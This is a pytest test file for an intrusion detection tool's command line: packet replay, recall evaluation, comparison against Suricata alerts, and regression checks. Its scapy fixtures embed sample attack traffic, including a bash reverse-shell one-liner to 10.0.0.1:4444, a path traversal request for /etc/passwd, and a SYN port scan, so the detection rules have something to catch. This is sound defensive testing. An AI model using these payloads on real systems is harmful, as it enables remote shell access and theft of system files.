"""Tests for the replay command line."""

import json
import os
import subprocess
import sys
from pathlib import Path
from typing import Optional

import pytest
from scapy.layers.inet import IP, TCP
from scapy.packet import Raw
from scapy.utils import wrpcap

from app.cli import EXIT_INPUT_ERROR, EXIT_OK, EXIT_REGRESSION, main
from app.core.logging import setup_logging

BACKEND_DIR = Path(__file__).resolve().parents[2]


@pytest.fixture(autouse=True)
def _restore_logging():
    """main() reconfigures the global logger; put it back afterwards."""
    yield
    setup_logging()


@pytest.fixture
def pcap_file(tmp_path: Path) -> Path:
    packets = [
        IP(src="172.28.0.10", dst="172.28.0.20")
        / TCP(dport=8080, flags="PA")
        / Raw(b"GET /files?f=../../etc/passwd HTTP/1.1\r\n"),
        IP(src="172.28.0.10", dst="172.28.0.20")
        / TCP(dport=4444, flags="PA")
        / Raw(b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1; /bin/bash"),
    ]
    for index, packet in enumerate(packets):
        packet.time = 1700000000 + index
    path = tmp_path / "sample.pcap"
    wrpcap(str(path), packets)
    return path


class TestReplayCommand:
    def test_writes_json_lines_to_stdout(
        self, pcap_file: Path, repo_rules_dir: Path, capsys: pytest.CaptureFixture
    ):
        code = main(["replay", str(pcap_file), "--rules-dir", str(repo_rules_dir)])

        out, err = capsys.readouterr()
        records = [json.loads(line) for line in out.splitlines()]
        assert code == EXIT_OK
        assert records, "expected at least one detection"
        assert {"timestamp", "rule", "severity", "src_ip", "dest_ip"} <= records[0].keys()
        assert "Replayed 2 packets" in err

    def test_writes_json_lines_to_output_file(
        self, pcap_file: Path, repo_rules_dir: Path, tmp_path: Path, capsys
    ):
        output = tmp_path / "detections.jsonl"

        code = main(
            [
                "replay",
                str(pcap_file),
                "--rules-dir",
                str(repo_rules_dir),
                "--output",
                str(output),
            ]
        )

        out, _ = capsys.readouterr()
        lines = output.read_text(encoding="utf-8").splitlines()
        assert code == EXIT_OK
        assert out == ""
        assert all(json.loads(line)["rule"] for line in lines)

    def test_missing_capture_is_an_input_error(self, tmp_path: Path, repo_rules_dir: Path, capsys):
        code = main(["replay", str(tmp_path / "absent.pcap"), "--rules-dir", str(repo_rules_dir)])

        assert code == EXIT_INPUT_ERROR
        assert "not found" in capsys.readouterr().err

    def test_empty_rules_directory_is_an_input_error(self, pcap_file: Path, tmp_path: Path, capsys):
        empty_dir = tmp_path / "no-rules"
        empty_dir.mkdir()

        code = main(["replay", str(pcap_file), "--rules-dir", str(empty_dir)])

        assert code == EXIT_INPUT_ERROR
        assert "no enabled rules" in capsys.readouterr().err

    def test_unreadable_capture_is_an_input_error(
        self, tmp_path: Path, repo_rules_dir: Path, capsys
    ):
        not_a_capture = tmp_path / "notes.pcap"
        not_a_capture.write_text("hello")

        code = main(["replay", str(not_a_capture), "--rules-dir", str(repo_rules_dir)])

        assert code == EXIT_INPUT_ERROR
        assert "not a readable capture" in capsys.readouterr().err

    def test_unwritable_output_is_an_input_error(
        self, pcap_file: Path, repo_rules_dir: Path, tmp_path: Path, capsys
    ):
        output = tmp_path / "missing-folder" / "detections.jsonl"

        code = main(
            [
                "replay",
                str(pcap_file),
                "--rules-dir",
                str(repo_rules_dir),
                "--output",
                str(output),
            ]
        )

        assert code == EXIT_INPUT_ERROR
        assert "error:" in capsys.readouterr().err


class TestReplayAsAProgram:
    def test_stdout_holds_only_json_lines(self, pcap_file: Path, tmp_path: Path):
        # A real process, so import-time output would also be caught.
        result = subprocess.run(
            [sys.executable, "-m", "app.cli", "replay", str(pcap_file)],
            cwd=BACKEND_DIR,
            env={**os.environ, "LOG_FILE": str(tmp_path / "ids.log")},
            capture_output=True,
            text=True,
            check=True,
        )

        lines = result.stdout.splitlines()
        assert lines, "expected detections on stdout"
        assert all(isinstance(json.loads(line), dict) for line in lines)
        assert "Replayed 2 packets" in result.stderr


def make_recording(directory: Path) -> Path:
    """A tiny labelled recording: a 20-port SYN scan and a benign request
    that trips the traversal rule, giving one false positive."""
    attacker, victim, benign = "172.28.0.10", "172.28.0.20", "172.28.0.30"
    packets = [
        IP(src=attacker, dst=victim) / TCP(sport=40000, dport=port, flags="S")
        for port in range(1000, 1020)
    ]
    packets.append(
        IP(src=benign, dst=victim)
        / TCP(sport=50000, dport=8080, flags="PA")
        / Raw(b"GET /files?f=../../etc/passwd HTTP/1.1\r\n")
    )
    for index, packet in enumerate(packets):
        packet.time = 1000 + index * 0.1
    directory.mkdir()
    wrpcap(str(directory / "capture.pcap"), packets)
    (directory / "labels.csv").write_text(
        "episode_id,name,attck_ids,src_ip,start_ts,end_ts,exit_code,evasion,description\n"
        f"1,port_scan,T1046,{attacker},1000,1002,0,,scan\n"
    )
    (directory / "manifest.json").write_text(
        json.dumps({"hosts": {"attacker": attacker, "victim": victim, "benign": benign}})
    )
    return directory


class TestEvaluateCommand:
    def test_writes_report_for_a_recording(self, tmp_path: Path, repo_rules_dir: Path, capsys):
        recording = make_recording(tmp_path / "tiny")
        report = tmp_path / "report.md"

        code = main(
            [
                "evaluate",
                str(recording),
                "--rules-dir",
                str(repo_rules_dir),
                "--output",
                str(report),
            ]
        )

        text = report.read_text(encoding="utf-8")
        assert code == EXIT_OK
        assert "| Attack episodes detected (recall) | 1 of 1 (100%) |" in text
        assert "source is the benign host" in text
        assert "Recall 100%" in capsys.readouterr().err

    def test_incomplete_recording_is_an_input_error(self, tmp_path: Path, capsys):
        recording = tmp_path / "empty"
        recording.mkdir()

        code = main(["evaluate", str(recording)])

        assert code == EXIT_INPUT_ERROR
        assert "capture.pcap" in capsys.readouterr().err


class TestEngineOption:
    @pytest.fixture
    def scan_capture(self, tmp_path: Path) -> Path:
        packets = [
            IP(src="172.28.0.10", dst="172.28.0.20") / TCP(sport=40000, dport=port, flags="S")
            for port in range(1, 21)
        ]
        for index, packet in enumerate(packets):
            packet.time = 1000 + index * 0.1
        path = tmp_path / "scan.pcap"
        wrpcap(str(path), packets)
        return path

    def rules_fired(self, capsys, *args: str) -> set[str]:
        assert main(list(args)) == EXIT_OK
        return {json.loads(line)["rule"] for line in capsys.readouterr().out.splitlines()}

    def test_v1_runs_only_content_rules(self, scan_capture, repo_rules_dir, capsys):
        rules = self.rules_fired(
            capsys,
            "replay",
            str(scan_capture),
            "--rules-dir",
            str(repo_rules_dir),
            "--engine",
            "v1",
        )

        # The per-packet SYN rule is switched off, so v1 sees no scan at all.
        assert rules == set()

    def test_v2_is_the_default_and_runs_behaviour_detectors(
        self, scan_capture, repo_rules_dir, capsys
    ):
        rules = self.rules_fired(
            capsys, "replay", str(scan_capture), "--rules-dir", str(repo_rules_dir)
        )

        assert rules == {"Port scan"}


class TestCompareCommand:
    def write_eve(self, directory: Path, run: Optional[dict] = None) -> Path:
        # One Suricata alert on the scan (1000.5 s), with no ATT&CK metadata.
        eve = directory / "eve.json"
        eve.write_text(
            json.dumps(
                {
                    "timestamp": "1970-01-01T00:16:40.500000+0000",
                    "event_type": "alert",
                    "proto": "TCP",
                    "src_ip": "172.28.0.10",
                    "src_port": 40000,
                    "dest_ip": "172.28.0.20",
                    "dest_port": 1005,
                    "alert": {
                        "signature_id": 2010935,
                        "signature": "ET SCAN Suspicious inbound",
                        "category": "Attempted Recon",
                        "severity": 2,
                    },
                }
            )
            + "\n",
            encoding="utf-8",
        )
        if run is not None:
            (directory / "run.json").write_text(json.dumps(run), encoding="utf-8")
        return eve

    def test_scores_both_tools_both_ways(self, tmp_path: Path, repo_rules_dir: Path):
        recording = make_recording(tmp_path / "tiny")
        eve = self.write_eve(
            tmp_path,
            {
                "suricata_version": "8.0.8",
                "rules_downloaded": "2026-12-14",
                "rules_enabled": 53737,
                "excluded_sids": [2200074],
                "home_net": "[172.28.0.20]",
                "wall_seconds": 100.0,
                "suricata_elapsed_seconds": 5.0,
            },
        )
        report = tmp_path / "report.md"

        code = main(
            [
                "compare",
                str(recording),
                "--eve",
                str(eve),
                "--rules-dir",
                str(repo_rules_dir),
                "--output",
                str(report),
            ]
        )

        text = report.read_text(encoding="utf-8")
        assert code == EXIT_OK
        assert ("| Attacks detected | 1 of 1 | 1 of 1 | 0 of 1 | 1 of 1 |") in text
        assert "version 8.0.8" in text and "53,737 enabled" in text
        assert "| Suricata | 5.0 s | 4 packets/s | 100.0 s |" in text

    def test_runs_without_run_json(self, tmp_path: Path, repo_rules_dir: Path):
        recording = make_recording(tmp_path / "tiny")
        report = tmp_path / "report.md"

        code = main(
            [
                "compare",
                str(recording),
                "--eve",
                str(self.write_eve(tmp_path)),
                "--rules-dir",
                str(repo_rules_dir),
                "--output",
                str(report),
            ]
        )

        assert code == EXIT_OK
        assert "no run.json found" in report.read_text(encoding="utf-8")

    def test_unreadable_eve_is_an_input_error(self, tmp_path: Path, capsys):
        recording = make_recording(tmp_path / "tiny")

        code = main(["compare", str(recording), "--eve", str(tmp_path / "missing.json")])

        assert code == EXIT_INPUT_ERROR
        assert "missing.json" in capsys.readouterr().err


class TestCheckDetectionsCommand:
    def run(self, recording, baseline, rules_dir, *extra):
        return main(
            [
                "check-detections",
                str(recording),
                "--baseline",
                str(baseline),
                "--rules-dir",
                str(rules_dir),
                *extra,
            ]
        )

    def test_write_then_check_passes(self, tmp_path, repo_rules_dir, capsys):
        recording = make_recording(tmp_path / "tiny")
        baseline = tmp_path / "baseline.json"

        assert self.run(recording, baseline, repo_rules_dir, "--write") == EXIT_OK
        assert self.run(recording, baseline, repo_rules_dir) == EXIT_OK
        assert "tiny: 1 of 1 attacks detected, 1 false positives" in capsys.readouterr().err

    def test_fewer_detections_than_the_baseline_fail(self, tmp_path, repo_rules_dir, capsys):
        recording = make_recording(tmp_path / "tiny")
        baseline = tmp_path / "baseline.json"
        baseline.write_text(
            json.dumps(
                {
                    "recordings": {
                        "tiny": {
                            "episodes": 1,
                            "detected": ["port_scan", "other"],
                            "false_positives": 0,
                        }
                    }
                }
            ),
            encoding="utf-8",
        )

        code = self.run(recording, baseline, repo_rules_dir)

        err = capsys.readouterr().err
        assert code == EXIT_REGRESSION
        assert "WORSE: tiny: `other` is no longer detected" in err
        assert "WORSE: tiny: false positives rose from 0 to 1" in err

    def test_missing_baseline_is_an_input_error(self, tmp_path, repo_rules_dir):
        recording = make_recording(tmp_path / "tiny")

        assert self.run(recording, tmp_path / "none.json", repo_rules_dir) == EXIT_INPUT_ERROR


class TestLoadCaptureCommand:
    @pytest.fixture
    def database(self, db_session, monkeypatch):
        """Point the command at the test database, already set up."""
        from app.database.init_db import add_missing_behaviour_detectors

        add_missing_behaviour_detectors(db_session)
        db_session.commit()
        monkeypatch.setattr(db_session, "close", lambda: None)
        monkeypatch.setattr("app.database.init_db.init_database", lambda: None)
        monkeypatch.setattr("app.database.session.SessionLocal", lambda: db_session)
        return db_session

    def test_alerts_carry_the_capture_times(self, tmp_path, database, capsys):
        from app.models.alert import Alert

        recording = make_recording(tmp_path / "tiny")

        code = main(["load-capture", str(recording / "capture.pcap")])

        (alert,) = database.query(Alert).all()
        assert code == EXIT_OK
        assert alert.source_ip == "172.28.0.10"
        assert alert.timestamp.year == 1970  # the recording's packets are timed at 1000 s
        assert "1 new alerts" in capsys.readouterr().err

    def test_never_blocks(self, tmp_path, database, monkeypatch):
        from app.models.blocked_ip import BlockedIP

        monkeypatch.setattr("app.core.config.settings.AUTO_BLOCK_ENABLED", True)
        recording = make_recording(tmp_path / "tiny")

        main(["load-capture", str(recording / "capture.pcap")])

        assert database.query(BlockedIP).count() == 0

    def test_missing_capture_is_an_input_error(self, tmp_path, capsys):
        assert main(["load-capture", str(tmp_path / "none.pcap")]) == EXIT_INPUT_ERROR
        assert "not found" in capsys.readouterr().err
